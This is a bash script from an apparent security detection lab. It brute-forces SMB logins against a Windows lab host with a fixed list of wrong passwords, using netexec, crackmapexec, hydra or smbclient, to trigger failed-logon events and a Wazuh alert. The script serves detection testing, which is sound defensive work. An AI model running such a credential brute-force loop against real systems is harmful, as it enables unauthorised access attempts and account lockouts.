#!/usr/bin/env bash
# Scenario B attack: SMB login brute force against the Windows target, to trigger
# repeated Windows 4625 (failed logon) events and a Wazuh multiple-failures alert.
# Lab-only, inside the isolated host-only network. Run on Kali:
#   bash /vagrant/scripts/guest/attack-smb-bruteforce.sh [target_ip]
set -u
# Lab subnet differs per laptop: derive it from Kali's own lab-net interface (the .20 address).
NET="$(ip -4 -o addr show 2>/dev/null | awk '{split($4,a,"/"); print a[1]}' | grep -E '\.20$' | head -1 | cut -d. -f1-3)"
TARGET="${1:-${NET:-192.168.3}.40}"
USER="Administrator"
# Wrong passwords on purpose: we want failed logons, not access.
PASSWORDS=(password 123456 admin letmein root toor Passw0rd Welcome1 qwerty abc123 pass123 vagrant123)

echo "[attack] SMB brute force -> $TARGET (user: $USER, ${#PASSWORDS[@]} attempts)"
date

run_nxc() { for p in "${PASSWORDS[@]}"; do "$1" smb "$TARGET" -u "$USER" -p "$p" 2>&1 | grep -Ei 'smb|logon|fail' | head -1; done; }

if command -v nxc >/dev/null 2>&1;            then echo "[attack] tool: nxc";            run_nxc nxc
elif command -v netexec >/dev/null 2>&1;      then echo "[attack] tool: netexec";        run_nxc netexec
elif command -v crackmapexec >/dev/null 2>&1; then echo "[attack] tool: crackmapexec";   run_nxc crackmapexec
elif command -v hydra >/dev/null 2>&1; then
  echo "[attack] tool: hydra"
  printf '%s\n' "${PASSWORDS[@]}" > /tmp/pw.txt
  hydra -l "$USER" -P /tmp/pw.txt -t 1 -W 1 "smb://$TARGET" 2>&1 | grep -Ei 'login|attempt|error|finished'
else
  echo "[attack] no smb tool found; using smbclient loop"
  for p in "${PASSWORDS[@]}"; do smbclient -L "//$TARGET/" -U "$USER%$p" 2>&1 | grep -Ei 'NT_STATUS|session' | head -1; done
fi
echo "[attack] done"; date
